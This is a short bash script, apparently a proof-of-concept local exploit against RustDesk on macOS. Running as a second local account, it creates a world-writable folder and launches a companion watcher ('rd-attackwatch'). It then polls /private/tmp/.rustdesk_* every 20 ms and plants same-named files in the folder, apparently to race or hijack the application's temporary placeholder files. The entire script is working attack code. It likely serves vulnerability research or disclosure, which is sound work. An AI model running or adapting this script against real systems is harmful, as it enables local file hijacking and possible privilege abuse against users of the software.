#!/bin/bash
# Runs as a second local account (rdother). Plants a file with each placeholder's name it can
# learn (listing /tmp, or FSEvents) in a folder this account owns and can read.
EVIL=${EVIL:-/Users/Shared/rd-evil}
mkdir -p "$EVIL" && chmod 777 "$EVIL"
id
# Also learn names from FSEvents, e.g. Finder's copy of the placeholder in a folder this account can list.
/Users/Shared/rd-attackwatch "$EVIL" &
seen=" "
while :; do
  for f in /private/tmp/.rustdesk_*; do
    [ -e "$f" ] || continue
    n="${f##*/}"
    case "$seen" in *" $n "*) continue ;; esac
    seen="$seen$n "
    touch "$EVIL/$n" && echo "$(date '+%T') planted $EVIL/$n ($(stat -f '%u' "$EVIL/$n"))"
  done
  sleep 0.02
done
